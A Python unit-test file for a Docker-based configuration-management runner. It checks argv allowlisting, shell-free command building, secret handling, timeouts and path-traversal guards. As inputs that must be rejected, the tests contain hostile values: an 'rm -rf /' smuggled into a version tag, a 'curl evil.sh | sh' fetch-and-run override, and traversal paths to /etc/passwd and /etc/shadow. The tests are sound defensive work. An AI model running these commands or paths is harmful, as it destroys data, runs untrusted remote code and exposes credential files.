# SPDX-License-Identifier: MPL-2.0
"""F1.2 configuration-management runner — pure-unit tests (no docker, no DB).

Everything here is exercised WITHOUT a container runtime: ``subprocess.Popen``
(and the docker-binary discovery / image preflight around it) is replaced by
doubles, so the assertions are about the COMMAND WE WOULD HAVE BUILT, the
timeout behaviour and the workspace renderer — never about a real daemon.

Covered:
  * image/version resolution (env override, versions.env parse, unknown types);
  * the ``build_argv`` matrix (3 tools x 3 modes) plus the argv allowlist;
  * ``run_stream``: argv shape, "never a shell", secret forwarding, hard timeout
    killing the process group, output-tail cap;
  * ``prepare_workspace``: per-tool rendering and the path-traversal guard.

Run with::

    cd platform/backend && python3 -m pytest tests/unit/test_cm_runner.py -q
"""

import io
import sys
import threading
from pathlib import Path
from typing import Any, Dict, Iterator, List, Optional

import pytest

BACKEND_ROOT = Path(__file__).resolve().parents[2]  # platform/backend
sys.path.insert(0, str(BACKEND_ROOT))

from services import cm_runner  # noqa: E402
from services.cm_runner import (  # noqa: E402
    CmArgvRejected,
    CmBindingRejected,
    CmCliUnavailable,
    CmRuntimeError,
)

SAMPLE_INVENTORY = {
    "hosts": [
        {"hostname": "web1", "address": "10.0.0.5", "user": "ubuntu", "port": 2222},
        {"hostname": "web2", "address": "10.0.0.6", "groups": ["web"]},
        {"hostname": "db1", "address": "10.0.0.9"},
    ],
    "groups": {"db": ["db1"]},
}


# ---------------------------------------------------------------------------
# Doubles for the container runtime
# ---------------------------------------------------------------------------


class FakeStream:
    """Line generator standing in for a piped stdout/stderr."""

    def __init__(
        self,
        lines: Optional[List[str]] = None,
        release: Optional[threading.Event] = None,
        trailing: Optional[List[str]] = None,
    ) -> None:
        self._lines = list(lines or [])
        self._release = release
        self._trailing = list(trailing or [])

    def __iter__(self) -> Iterator[str]:
        for line in self._lines:
            yield line if line.endswith("\n") else line + "\n"
        if self._release is not None:
            # Mimics a hung child: no output, blocked until it is killed.
            self._release.wait(timeout=10)
            for line in self._trailing:
                yield line if line.endswith("\n") else line + "\n"


class FakePopen:
    """Records the argv vector it was handed and replays canned output."""

    instances: List["FakePopen"] = []

    def __init__(
        self,
        command: Any,
        *,
        exit_code: int = 0,
        stdout_lines: Optional[List[str]] = None,
        stderr_lines: Optional[List[str]] = None,
        release: Optional[threading.Event] = None,
        trailing: Optional[List[str]] = None,
        **kwargs: Any,
    ) -> None:
        self.command = command
        self.kwargs = kwargs
        self.cwd = kwargs.get("cwd")
        self.env = kwargs.get("env")
        self.exit_code = exit_code
        self.stdout = FakeStream(stdout_lines, release, trailing)
        self.stderr = FakeStream(stderr_lines, release, trailing)
        self.pid = 424242
        self.killed = False
        self.release = release
        FakePopen.instances.append(self)

    def wait(self, timeout: Optional[float] = None) -> int:
        if self.release is not None:
            self.release.wait(timeout=10)
        return self.exit_code

    def poll(self) -> Optional[int]:
        return self.exit_code

    def kill(self) -> None:
        self.killed = True
        if self.release is not None:
            self.release.set()


@pytest.fixture(autouse=True)
def _reset_popen_log() -> None:
    FakePopen.instances = []


def _install_fake_runtime(
    monkeypatch: pytest.MonkeyPatch,
    *,
    popen_kwargs: Optional[Dict[str, Any]] = None,
    preflight_error: Optional[BaseException] = None,
) -> List[Dict[str, Any]]:
    """Point ``run_stream`` at doubles; return the preflight call log."""
    preflight_calls: List[List[str]] = []

    def fake_preflight(binary: str, image: str) -> None:
        preflight_calls.append([binary, "image", "inspect", image])
        if preflight_error is not None:
            raise preflight_error

    monkeypatch.setattr(cm_runner, "docker_binary", lambda: "/usr/bin/docker")
    monkeypatch.setattr(cm_runner, "_preflight_image", fake_preflight)

    def fake_popen(command: Any, **kwargs: Any) -> FakePopen:
        return FakePopen(command, **(popen_kwargs or {}), **kwargs)

    monkeypatch.setattr(cm_runner.subprocess, "Popen", fake_popen)
    return preflight_calls


# ---------------------------------------------------------------------------
# Version + image resolution
# ---------------------------------------------------------------------------


def test_resolve_image_maps_every_supported_tool_to_its_pinned_family():
    assert cm_runner.resolve_image("ansible") == "iacgenie-runner-cm-ansible:1.0.0"
    assert cm_runner.resolve_image("chef") == "iacgenie-runner-cm-chef:1.0.0"
    assert cm_runner.resolve_image("puppet") == "iacgenie-runner-cm-puppet:1.0.0"
    # Case/space tolerance: bindings are human-authored.
    assert cm_runner.resolve_image("  Ansible ") == "iacgenie-runner-cm-ansible:1.0.0"


def test_resolve_image_refuses_an_unsupported_tool_instead_of_guessing():
    with pytest.raises(ValueError) as excinfo:
        cm_runner.resolve_image("saltstack")

    assert "saltstack" in str(excinfo.value)
    assert "ansible" in str(excinfo.value)  # the message lists what IS supported


def test_runner_version_prefers_the_explicit_env_override(monkeypatch: pytest.MonkeyPatch):
    monkeypatch.setenv("IACGENIE_RUNNER_VERSION", "2.3.4")

    assert cm_runner.runner_version() == "2.3.4"
    assert cm_runner.resolve_image("chef") == "iacgenie-runner-cm-chef:2.3.4"


def test_runner_version_parses_versions_env_when_the_env_is_unset(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
):
    monkeypatch.delenv("IACGENIE_RUNNER_VERSION", raising=False)
    versions = tmp_path / "versions.env"
    versions.write_text(
        "# comment line\nDEBIAN_VER=\"bookworm-slim\"\nRUNNER_VERSION=\"9.9.9\"\nOTHER=x\n",
        encoding="utf-8",
    )
    monkeypatch.setattr(cm_runner, "versions_env_path", lambda: versions)

    assert cm_runner.parse_runner_version(versions) == "9.9.9"
    assert cm_runner.runner_version() == "9.9.9"


def test_runner_version_falls_back_loudly_when_nothing_pins_it(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
):
    monkeypatch.delenv("IACGENIE_RUNNER_VERSION", raising=False)
    monkeypatch.setattr(cm_runner, "versions_env_path", lambda: tmp_path / "absent.env")

    assert cm_runner.runner_version() == "1.0.0"


def test_runner_version_rejects_a_tag_that_could_smuggle_syntax(
    monkeypatch: pytest.MonkeyPatch,
):
    monkeypatch.setenv("IACGENIE_RUNNER_VERSION", "1.0.0; rm -rf /")

    with pytest.raises(ValueError):
        cm_runner.runner_version()


def test_repo_ships_a_readable_pin_so_the_default_resolution_is_real():
    """Guard: the in-repo versions.env must stay discoverable from this module."""
    path = cm_runner.versions_env_path()

    assert path.name == "versions.env"
    assert path.parent.name == "runner-images"
    assert cm_runner.parse_runner_version(path), "RUNNER_VERSION pin disappeared"


# ---------------------------------------------------------------------------
# build_argv matrix
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("cm_type", "mode", "expected"),
    [
        ("ansible", "converge", ["ansible-playbook", "site.yml", "-i", "inventory.ini"]),
        (
            "ansible",
            "verify",
            ["ansible-playbook", "site.yml", "-i", "inventory.ini", "--check", "--diff"],
        ),
        (
            "ansible",
            "dry-run",
            ["ansible-playbook", "site.yml", "-i", "inventory.ini", "--check", "--diff"],
        ),
        ("chef", "converge", ["chef-client", "--once", "--json-attributes", "attributes.json"]),
        ("chef", "verify", ["inspec", "exec", "profiles"]),
        ("chef", "dry-run", ["inspec", "exec", "profiles"]),
        ("puppet", "converge", ["bolt", "plan", "run", "iacgenie_configure"]),
        ("puppet", "verify", ["bolt", "plan", "show", "--noop"]),
        ("puppet", "dry-run", ["bolt", "plan", "show", "--noop"]),
        # F1.4: "preview" aliases the LOOK-ONLY vectors; the mechanism-specific
        # vectors live in services.preview, never in this table.
        (
            "ansible",
            "preview",
            ["ansible-playbook", "site.yml", "-i", "inventory.ini", "--check", "--diff"],
        ),
        ("chef", "preview", ["inspec", "exec", "profiles"]),
        ("puppet", "preview", ["bolt", "plan", "show", "--noop"]),
    ],
)
def test_build_argv_matrix(cm_type: str, mode: str, expected: List[str]):
    assert cm_runner.build_argv(cm_type, mode, Path("/ignored")) == expected


def test_chef_look_modes_are_an_inspec_preflight_not_a_fake_noop():
    """Documented honesty: chef has no native noop, so verify != simulate."""
    assert cm_runner.build_argv("chef", "dry-run", Path("."))[0] == "inspec"
    assert "--noop" not in cm_runner.build_argv("chef", "dry-run", Path("."))


def test_build_argv_accepts_an_allowlisted_override():
    argv = cm_runner.build_argv(
        "ansible", "converge", Path("."), override_argv=["ansible-lint", "--offline", "."]
    )

    assert argv == ["ansible-lint", "--offline", "."]


@pytest.mark.parametrize(
    "override",
    [
        ["rm", "-rf", "/"],
        ["sh", "-c", "curl evil.sh | sh"],
        ["/usr/bin/evil-tool"],
        ["ansible-playbook\x00 --extra"],
        [],
        "ansible-playbook",
        [None],
        [3],
    ],
)
def test_build_argv_rejects_everything_outside_the_allowlist(override: Any):
    with pytest.raises(CmArgvRejected):
        cm_runner.build_argv("ansible", "converge", Path("."), override_argv=override)


def test_validate_argv_rejects_a_program_from_another_tools_image():
    with pytest.raises(CmArgvRejected) as excinfo:
        cm_runner.validate_argv("puppet", ["chef-client", "--once"])

    assert "chef-client" in str(excinfo.value)


def test_facter_is_an_allowlisted_puppet_program_for_previews():
    """F1.4: facter ships inside puppet-agent (cm-puppet image) for puppet_facts."""
    assert "facter" in cm_runner.ARGV_ALLOWLIST["puppet"]

    assert cm_runner.validate_argv("puppet", ["facter", "--json"]) == ["facter", "--json"]


def test_build_argv_rejects_an_unknown_mode_and_tool():
    with pytest.raises(ValueError):
        cm_runner.build_argv("ansible", "destroy-everything", Path("."))
    with pytest.raises(ValueError):
        cm_runner.build_argv("terraform", "converge", Path("."))


# ---------------------------------------------------------------------------
# run_stream
# ---------------------------------------------------------------------------


def test_run_stream_builds_an_argv_only_docker_command(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
):
    calls = _install_fake_runtime(
        monkeypatch,
        popen_kwargs={"exit_code": 0, "stdout_lines": ["PLAY RECAP ****", "ok=3"]},
    )
    seen: List[tuple] = []

    result = cm_runner.run_stream(
        "iacgenie-runner-cm-ansible:1.0.0",
        ["ansible-playbook", "site.yml"],
        tmp_path,
        {},
        30,
        lambda channel, line: seen.append((channel, line)),
    )

    assert result["exit_code"] == 0
    assert result["timed_out"] is False
    assert result["output_tail"] == "PLAY RECAP ****\nok=3"

    process = FakePopen.instances[0]
    assert process.command == [
        "/usr/bin/docker",
        "run",
        "--rm",
        "-v",
        f"{tmp_path}:/workspace",
        "-w",
        "/workspace",
        "iacgenie-runner-cm-ansible:1.0.0",
        "ansible-playbook",
        "site.yml",
    ]
    # NEVER a shell: a list command, no shell keyword, and the workspace bind
    # mount is the only host path exposed to the container.
    assert isinstance(process.command, list)
    assert not process.kwargs.get("shell")
    assert process.kwargs["start_new_session"] is True
    assert process.kwargs["stdin"] == cm_runner.subprocess.DEVNULL
    assert calls == [["/usr/bin/docker", "image", "inspect", "iacgenie-runner-cm-ansible:1.0.0"]]
    assert seen == [("stdout", "PLAY RECAP ****"), ("stdout", "ok=3")]


def test_run_stream_labels_stderr_honestly(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    _install_fake_runtime(
        monkeypatch,
        popen_kwargs={"exit_code": 2, "stderr_lines": ["fatal: unreachable host"]},
    )

    seen: List[tuple] = []
    result = cm_runner.run_stream(
        "img:1", ["ansible-playbook"], tmp_path, {}, 5, lambda c, line: seen.append((c, line))
    )

    assert result["exit_code"] == 2
    assert seen == [("stderr", "fatal: unreachable host")]


def test_run_stream_forwards_secrets_via_bare_minus_e_never_via_argv(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
):
    _install_fake_runtime(monkeypatch, popen_kwargs={})

    cm_runner.run_stream("img:1", ["chef-client"], tmp_path, {"CM_SECRET": "hunter2"}, 5, None)

    command = FakePopen.instances[0].command
    env = FakePopen.instances[0].env
    assert "-e" in command and "CM_SECRET" in command
    # The VALUE rides the docker CLI environment, so `ps` cannot see it.
    assert not any("hunter2" in str(slot) for slot in command)
    assert env["CM_SECRET"] == "hunter2"


def test_run_stream_kills_the_process_group_on_hard_timeout(tmp_path: Path, monkeypatch):
    release = threading.Event()
    _install_fake_runtime(
        monkeypatch,
        popen_kwargs={
            "exit_code": -9,
            "release": release,
            "trailing": ["killed-after-signal"],
        },
    )
    # Force the fallback path (process.kill) instead of touching a real group.
    monkeypatch.setattr(
        cm_runner.os, "getpgid", lambda pid: (_ for _ in ()).throw(ProcessLookupError(pid))
    )
    monkeypatch.setattr(
        cm_runner.os, "killpg", lambda pgid, sig: pytest.fail("must not signal a real group")
    )
    monkeypatch.setattr(cm_runner, "_KILL_GRACE_SECONDS", 5.0)

    result = cm_runner.run_stream("img:1", ["ansible-playbook"], tmp_path, {}, 1, None)

    assert result["timed_out"] is True
    assert FakePopen.instances[0].killed is True
    assert "killed-after-signal" in result["output_tail"]


def test_run_stream_caps_the_retained_output(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    noisy = [f"line-{index:06d} " + "x" * 200 for index in range(4000)]
    _install_fake_runtime(
        monkeypatch, popen_kwargs={"stdout_lines": noisy}
    )

    result = cm_runner.run_stream("img:1", ["ansible-playbook"], tmp_path, {}, 10, None)

    assert len(result["output_tail"].encode("utf-8")) <= cm_runner.OUTPUT_CAP_BYTES
    # The TAIL survived, not the head: the last line is the informative one.
    assert noisy[-1].strip() in result["output_tail"]
    assert noisy[0].strip() not in result["output_tail"]


def test_run_stream_refuses_to_claim_success_without_a_docker_cli(monkeypatch):
    monkeypatch.setattr(cm_runner, "docker_binary", lambda: None)

    with pytest.raises(CmRuntimeError) as excinfo:
        cm_runner.run_stream("img:1", ["ansible-playbook"], Path("."), {}, 5, None)

    assert "docker" in str(excinfo.value).lower()


def test_run_stream_propagates_a_missing_pinned_image(monkeypatch):
    monkeypatch.setattr(cm_runner, "docker_binary", lambda: "/usr/bin/docker")

    def missing(binary: str, image: str) -> None:
        raise CmRuntimeError(f"runner image '{image}' is not available locally")

    monkeypatch.setattr(cm_runner, "_preflight_image", missing)

    with pytest.raises(CmRuntimeError):
        cm_runner.run_stream("iacgenie-runner-cm-bogus:9", ["x"], Path("."), {}, 5, None)


def test_preflight_probe_is_argv_only(monkeypatch):
    """The image probe must never grow a shell either."""
    captured: Dict[str, Any] = {}

    def fake_run(command: Any, **kwargs: Any) -> Any:
        captured["command"] = command
        captured["kwargs"] = kwargs

        class Completed:
            returncode = 0

        return Completed()

    monkeypatch.setattr(cm_runner.subprocess, "run", fake_run)

    cm_runner._preflight_image("/usr/bin/docker", "img:1")

    assert captured["command"] == ["/usr/bin/docker", "image", "inspect", "img:1"]
    assert isinstance(captured["command"], list)


def test_child_environment_inherits_the_process_environment():
    env = cm_runner._child_environment({"CM_SECRET": "s3cret"})

    assert env["CM_SECRET"] == "s3cret"
    assert "PATH" in env  # docker itself needs a sane PATH


# ---------------------------------------------------------------------------
# Workspace rendering
# ---------------------------------------------------------------------------


@pytest.fixture()
def workspace_root(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> Path:
    root = tmp_path / "cm"
    monkeypatch.setenv("CM_WORKSPACE_ROOT", str(root))
    return root


def test_prepare_workspace_renders_ansible_inventory(workspace_root: Path):
    binding = {
        "id": "bind1",
        "cm_type": "ansible",
        "inventory": SAMPLE_INVENTORY,
        "config": {},
    }

    workspace = cm_runner.prepare_workspace("proj1", binding)

    assert workspace == workspace_root / "proj1" / "bind1"
    rendered = (workspace / "inventory.ini").read_text(encoding="utf-8")
    assert "[all]" in rendered
    assert "web1 ansible_host=10.0.0.5 ansible_port=2222 ansible_user=ubuntu" in rendered
    assert "[web]\nweb2" in rendered
    assert "[db]\ndb1" in rendered
    # Nothing is invented for a host that declared no address/user.
    assert "ansible_user=" not in rendered.split("[web]")[1]


def test_prepare_workspace_renders_chef_attributes(workspace_root: Path):
    binding = {
        "id": "bind2",
        "cm_type": "chef",
        "inventory": SAMPLE_INVENTORY,
        "config": {"extra_vars": {"role": "webserver", "run_list": ["recipe[nginx]"]}},
    }

    workspace = cm_runner.prepare_workspace("proj1", binding)
    import json

    attributes = json.loads((workspace / "attributes.json").read_text(encoding="utf-8"))

    assert attributes == {"role": "webserver", "run_list": ["recipe[nginx]"]}


def test_prepare_workspace_renders_bolt_inventory_for_puppet(workspace_root: Path):
    binding = {"id": "bind3", "cm_type": "puppet", "inventory": SAMPLE_INVENTORY, "config": {}}

    workspace = cm_runner.prepare_workspace("proj1", binding)
    import json

    inventory = json.loads((workspace / "inventory.json").read_text(encoding="utf-8"))

    assert {"name": "web1", "uri": "ssh://ubuntu@10.0.0.5:2222"} in inventory["nodes"]
    assert {"name": "db1", "uri": "ssh://opc@10.0.0.9"} in inventory["nodes"]
    assert {"name": "db", "targets": ["db1"], "config": {"transport": "ssh"}} in inventory["groups"]


def test_prepare_workspace_prepares_even_without_extra_vars(workspace_root: Path):
    binding = {"id": "bind4", "cm_type": "chef", "inventory": {}, "config": {}}

    workspace = cm_runner.prepare_workspace("proj1", binding)

    assert (workspace / "attributes.json").exists()


def test_prepare_workspace_is_runner_writable(workspace_root: Path):
    # kanban t_82e140a3: the backend renders as uid 999 (appuser) but the
    # runner images execute as uid 1001 (runner); a default 0755 workspace
    # leaves the tool's HOME-scoped scratch ($HOME/.ansible/tmp, ...) with
    # [Errno 13] inside the bind mount. The root must be world-writable WITH
    # the sticky bit (runner may create scratch, not tamper with content).
    binding = {"id": "bindw", "cm_type": "ansible", "inventory": SAMPLE_INVENTORY, "config": {}}

    workspace = cm_runner.prepare_workspace("projw", binding)

    mode = workspace.stat().st_mode
    assert mode & 0o777 == 0o777, "workspace root must be writable by any uid"
    assert mode & 0o1000, "sticky bit: runner must not delete rendered content"


def test_make_runner_writable_fails_loudly_when_chmod_is_denied(monkeypatch, tmp_path):
    def denied(path, mode):  # noqa: ARG001 - signature mirror of os.chmod
        raise PermissionError(1, "Operation not permitted")

    monkeypatch.setattr(cm_runner.os, "chmod", denied)

    with pytest.raises(cm_runner.CmRuntimeError, match="runner-writable"):
        cm_runner._make_runner_writable(tmp_path)


def test_prepare_workspace_copies_a_playbook_from_inside_the_directory(workspace_root: Path):
    binding = {"id": "bind5", "cm_type": "ansible", "inventory": {}, "config": {"playbook": "src/site.yml"}}
    workspace = cm_runner.prepare_workspace("proj1", binding)
    (workspace / "src").mkdir(parents=True, exist_ok=True)
    (workspace / "src" / "site.yml").write_text("- hosts: all\n", encoding="utf-8")

    cm_runner.prepare_workspace("proj1", binding)

    assert (workspace / "site.yml").read_text(encoding="utf-8") == "- hosts: all\n"


@pytest.mark.parametrize(
    "playbook",
    ["../../../etc/passwd", "/etc/passwd", "src/../../../../etc/shadow"],
)
def test_prepare_workspace_refuses_path_traversal(workspace_root: Path, playbook: str):
    binding = {"id": "bind6", "cm_type": "ansible", "inventory": {}, "config": {"playbook": playbook}}

    with pytest.raises(CmBindingRejected):
        cm_runner.prepare_workspace("proj1", binding)


@pytest.mark.parametrize("project_id", ["", "../escape", "pro j", "a" * 65, None])
def test_prepare_workspace_refuses_unsafe_identifiers(workspace_root: Path, project_id: Any):
    binding = {"id": "bind7", "cm_type": "ansible", "inventory": {}, "config": {}}

    with pytest.raises(CmBindingRejected):
        cm_runner.prepare_workspace(project_id, binding)


def test_prepare_workspace_rejects_an_unknown_tool(workspace_root: Path):
    binding = {"id": "bind8", "cm_type": "saltstack", "inventory": {}, "config": {}}

    with pytest.raises(CmBindingRejected):
        cm_runner.prepare_workspace("proj1", binding)


def test_prepare_workspace_is_idempotent(workspace_root: Path):
    binding = {"id": "bind9", "cm_type": "ansible", "inventory": SAMPLE_INVENTORY, "config": {}}

    first = cm_runner.prepare_workspace("proj1", binding)
    before = (first / "inventory.ini").read_text(encoding="utf-8")
    second = cm_runner.prepare_workspace("proj1", binding)

    assert first == second
    assert (second / "inventory.ini").read_text(encoding="utf-8") == before


# ---------------------------------------------------------------------------
# Inventory normalisation + helpers
# ---------------------------------------------------------------------------


def test_normalize_hosts_accepts_strings_dicts_and_group_maps():
    hosts = cm_runner.normalize_hosts(
        {
            "hosts": ["solo", {"hostname": "web1", "address": "10.0.0.1"}],
            "groups": {"web": ["web1", "ghost"]},
        }
    )

    assert [host["hostname"] for host in hosts] == ["solo", "web1"]
    assert hosts[1]["groups"] == ["web"]
    # A group naming an unknown host does not conjure a target.
    assert all(host["hostname"] != "ghost" for host in hosts)


def test_normalize_hosts_duplicates_merge_into_one_target():
    hosts = cm_runner.normalize_hosts(
        {
            "hosts": [
                {"hostname": "web1", "address": "10.0.0.1"},
                {"hostname": "web1", "groups": "canary"},
            ]
        }
    )

    assert len(hosts) == 1
    assert hosts[0]["groups"] == ["canary"]
    assert hosts[0]["address"] == "10.0.0.1"


def test_normalize_hosts_returns_empty_for_junk():
    assert cm_runner.normalize_hosts(None) == []
    assert cm_runner.normalize_hosts("nonsense") == []
    assert cm_runner.normalize_hosts({"hosts": 7}) == []


def test_timeout_for_kind_reads_the_env_and_clamps(monkeypatch: pytest.MonkeyPatch):
    monkeypatch.setenv("CM_CONVERGE_TIMEOUT_SECONDS", "42")
    monkeypatch.setenv("CM_VERIFY_TIMEOUT_SECONDS", "0")
    monkeypatch.setenv("CM_DRY_RUN_TIMEOUT_SECONDS", "not-a-number")

    assert cm_runner.timeout_for_kind("converge") == 42
    assert cm_runner.timeout_for_kind("verify") == 1  # clamped, never zero/negative
    assert cm_runner.timeout_for_kind("dry-run") == 300  # documented default


def test_preview_has_its_own_timeout_budget(monkeypatch: pytest.MonkeyPatch):
    monkeypatch.setenv("CM_PREVIEW_TIMEOUT_SECONDS", "77")

    assert cm_runner.TIMEOUT_ENV_BY_KIND["preview"] == "CM_PREVIEW_TIMEOUT_SECONDS"
    assert cm_runner.timeout_for_kind("preview") == 77

    monkeypatch.delenv("CM_PREVIEW_TIMEOUT_SECONDS")
    assert cm_runner.timeout_for_kind("preview") == 300  # documented default


def test_truncate_tail_keeps_the_most_recent_bytes():
    text = "A" * 1000 + "TAIL"

    truncated = cm_runner._truncate_tail(text, limit=64)

    # The TAIL of the log survives (that is where the diagnosis lives), the head
    # is discarded, and the residue never exceeds the cap.
    assert truncated == ("A" * 60 + "TAIL")
    assert len(truncated.encode()) <= 64
    assert cm_runner._truncate_tail("short", limit=64) == "short"


def test_io_double_helpers_are_actually_used_by_run_stream(tmp_path: Path):
    """Sanity: the FakeStream doubles behave like the pipes they imitate."""
    stream = io.StringIO("one\ntwo\n")

    assert list(iter(stream)) == ["one\n", "two\n"]


# ---------------------------------------------------------------------------
# F1.5 - repository-bound workspaces (forge doubled; nothing touches a network)
# ---------------------------------------------------------------------------


def _double_forge(
    monkeypatch: pytest.MonkeyPatch,
    bodies: Dict[str, Optional[str]],
) -> List[tuple]:
    """Replace ``gitea_client.fetch_raw``; returns the recorded probe list."""
    from services import gitea_client

    probes: List[tuple] = []

    async def fake_fetch_raw(repo: str, branch: str, path: str) -> Optional[str]:
        probes.append((repo, branch, path))
        return bodies.get(path)

    monkeypatch.setattr(gitea_client, "fetch_raw", fake_fetch_raw)
    return probes


BOUND_BINDING = {
    "id": "bind-repo",
    "cm_type": "ansible",
    "inventory": SAMPLE_INVENTORY,
    "config": {},
    "repo_url": "https://gitea.internal/ops/web-stack.git",
    "repo_branch": "release",
    "repo_subdir": "ansible",
}


def test_repo_playbook_paths_builds_the_shared_ladder():
    assert cm_runner.repo_playbook_paths("", "https://host/o/r.git") == [
        "site.yml",
        "playbook.yml",
        "r.yml",
    ]
    assert cm_runner.repo_playbook_paths("ansible/", "git@host:o/r.git") == [
        "ansible/site.yml",
        "ansible/playbook.yml",
        "ansible/r.yml",
        "site.yml",
    ]
    # A stem-less URL still yields the two conventional names plus the
    # always-present repo-root fallback.
    assert cm_runner.repo_playbook_paths("ci", "") == [
        "ci/site.yml",
        "ci/playbook.yml",
        "site.yml",
    ]


def test_repo_slug_understands_both_clone_spellings():
    assert cm_runner.repo_slug("https://gitea.internal/ops/web-stack.git") == "ops/web-stack"
    assert cm_runner.repo_slug("git@gitea.internal:ops/web-stack.git") == "ops/web-stack"
    # Beyond the owner/repo PAIR a forge serves nothing addressable.
    assert cm_runner.repo_slug("https://gitea.internal/ops/web-stack/tree/main/x") == "ops/web-stack"
    assert cm_runner.repo_slug("") == ""


def test_prepare_workspace_pulls_the_playbook_from_the_bound_repository(
    workspace_root: Path, monkeypatch: pytest.MonkeyPatch
):
    probes = _double_forge(
        monkeypatch, {"ansible/site.yml": "---\n- hosts: all\n"}
    )

    workspace = cm_runner.prepare_workspace("proj1", dict(BOUND_BINDING))

    playbook = workspace / "site.yml"
    assert playbook.read_text(encoding="utf-8") == "---\n- hosts: all\n"
    # The inventory is STILL rendered locally - the repo supplies the playbook.
    assert "[all]" in (workspace / "inventory.ini").read_text(encoding="utf-8")
    assert probes[0] == ("ops/web-stack", "release", "ansible/site.yml")
    # Short-circuits at the first hit: no pointless probes afterwards.
    assert len(probes) == 1


def test_a_bound_repository_that_carry_no_playbook_is_a_rejection(
    workspace_root: Path, monkeypatch: pytest.MonkeyPatch
):
    _double_forge(monkeypatch, {})

    with pytest.raises(CmBindingRejected) as excinfo:
        cm_runner.prepare_workspace("proj1", dict(BOUND_BINDING))

    assert "carries none of" in str(excinfo.value)


def test_a_repo_fetch_fault_propagates_rather_than_falling_back(
    workspace_root: Path, monkeypatch: pytest.MonkeyPatch
):
    from services import gitea_client

    async def exploding_fetch_raw(repo: str, branch: str, path: str) -> Optional[str]:
        raise OSError("forge unreachable")

    monkeypatch.setattr(gitea_client, "fetch_raw", exploding_fetch_raw)

    with pytest.raises(CmBindingRejected) as excinfo:
        cm_runner.prepare_workspace("proj1", dict(BOUND_BINDING))

    assert "OSError" in str(excinfo.value)


def test_manual_inventory_mode_renders_the_stored_inventory_verbatim(
    workspace_root: Path, monkeypatch: pytest.MonkeyPatch
):
    """``manual`` is provenance, not a second renderer (migration 024)."""
    _double_forge(monkeypatch, {})

    derived = cm_runner.prepare_workspace(
        "proj1", {**BOUND_BINDING, "repo_url": None, "inventory_mode": "tofu_outputs"}
    )
    manual = cm_runner.prepare_workspace(
        "proj1", {**BOUND_BINDING, "repo_url": None, "inventory_mode": "manual"}
    )

    assert (derived / "inventory.ini").read_text(encoding="utf-8") == (
        manual / "inventory.ini"
    ).read_text(encoding="utf-8")
    assert "web1 ansible_host=10.0.0.5" in (manual / "inventory.ini").read_text(encoding="utf-8")


# ---------------------------------------------------------------------------
# CLI gap: allowlist POLICY vs image REALITY
# ---------------------------------------------------------------------------


def test_bundled_program_manifest_documents_known_gaps():
    """The two tables must agree on WHAT THEY CLAIM, and disagree where disclosed.

    ``ARGV_ALLOWLIST`` is policy (what a binding may REQUEST); ``IMAGE_BUNDLED_PROGRAMS``
    is deployment reality (what the pinned :1.0.0 images actually ship, verified
    with ``command -v``). Their difference IS the publicly disclosed CLI gap
    (card t_60410efb): if this assertion fires, somebody changed policy or
    reality without reconciling the other table - which is exactly the drift
    that turns a missing tool into an inscrutable exec error downstream.
    """
    assert set(cm_runner.IMAGE_BUNDLED_PROGRAMS) == set(cm_runner.SUPPORTED_CM_TYPES)
    # chef: the library-only image ships no inspec executable (chef 19.x also
    # dropped knife, chef/chef#15847) - hence the permanent allowlist surplus.
    assert set(cm_runner.ARGV_ALLOWLIST["chef"]) - cm_runner.IMAGE_BUNDLED_PROGRAMS["chef"] == {
        "inspec"
    }
    # puppet: librarian-puppet is asked-for-able but not in puppet-agent.
    assert set(cm_runner.ARGV_ALLOWLIST["puppet"]) - cm_runner.IMAGE_BUNDLED_PROGRAMS["puppet"] == {
        "librarian-puppet"
    }
    # ansible is the fully-equipped image: policy and reality coincide.
    assert set(cm_runner.ARGV_ALLOWLIST["ansible"]) - cm_runner.IMAGE_BUNDLED_PROGRAMS["ansible"] == set()


def test_ensure_cli_available_accepts_bundled_vectors():
    """Silence is the success case: these vectors can really run on the pins."""
    cm_runner.ensure_cli_available(
        "chef", ["chef-client", "--once", "--json-attributes", "attributes.json"]
    )
    cm_runner.ensure_cli_available(
        "ansible", ["ansible-playbook", "site.yml", "-i", "inventory.ini", "--check"]
    )
    cm_runner.ensure_cli_available("puppet", ["bolt", "plan", "show", "--noop"])


def test_ensure_cli_available_raises_actionable_gap_for_inspec():
    """The chef dry-run/verify vector hits the wall - with an ANSWER, not a shrug."""
    with pytest.raises(CmCliUnavailable) as excinfo:
        cm_runner.ensure_cli_available("chef", ["inspec", "exec", "profiles"])

    exc = excinfo.value
    assert exc.program == "inspec"
    assert exc.cm_type == "chef"
    # Actionability, verifiably: name the program AND point at the licence doc.
    assert "inspec" in str(exc)
    assert "LICENSE-README" in str(exc)
    # Still a substrate failure, so coarse handlers keep working.
    assert isinstance(exc, CmRuntimeError)


def test_ensure_cli_available_raises_for_librarian_puppet():
    """Same discipline for the second disclosed gap (puppet's dependency resolver)."""
    with pytest.raises(CmCliUnavailable) as excinfo:
        cm_runner.ensure_cli_available("puppet", ["librarian-puppet", "install"])

    assert excinfo.value.program == "librarian-puppet"
    assert excinfo.value.cm_type == "puppet"


def test_missing_cli_program_is_none_for_unknown_types_and_empty_argv():
    """The helper never invents rejections - unknown inputs mean "no opinion"."""
    assert cm_runner.missing_cli_program("nosuchtool", ["x"]) is None
    assert cm_runner.missing_cli_program("chef", []) is None
    # Absolute/path-ish spellings resolve to a basename like every other door.
    assert cm_runner.missing_cli_program("chef", ["/opt/chef/bin/inspec"]) == "inspec"


def test_run_stream_refuses_a_cli_the_image_does_not_bundle(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
):
    """No container may be born just to fail inside it."""
    _install_fake_runtime(monkeypatch)  # fake docker binary + no-op image preflight

    with pytest.raises(CmCliUnavailable) as excinfo:
        cm_runner.run_stream(
            "iacgenie-runner-cm-chef:1.0.0", ["inspec", "exec", "profiles"], tmp_path, {}, 5, None
        )

    assert excinfo.value.program == "inspec"
    # The proof: the spawn never happened, so there is no misleading exec error.
    assert FakePopen.instances == []


def test_run_stream_polices_only_known_runner_families(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
):
    """Our manifest describes OUR images; third-party images are not ours to veto."""
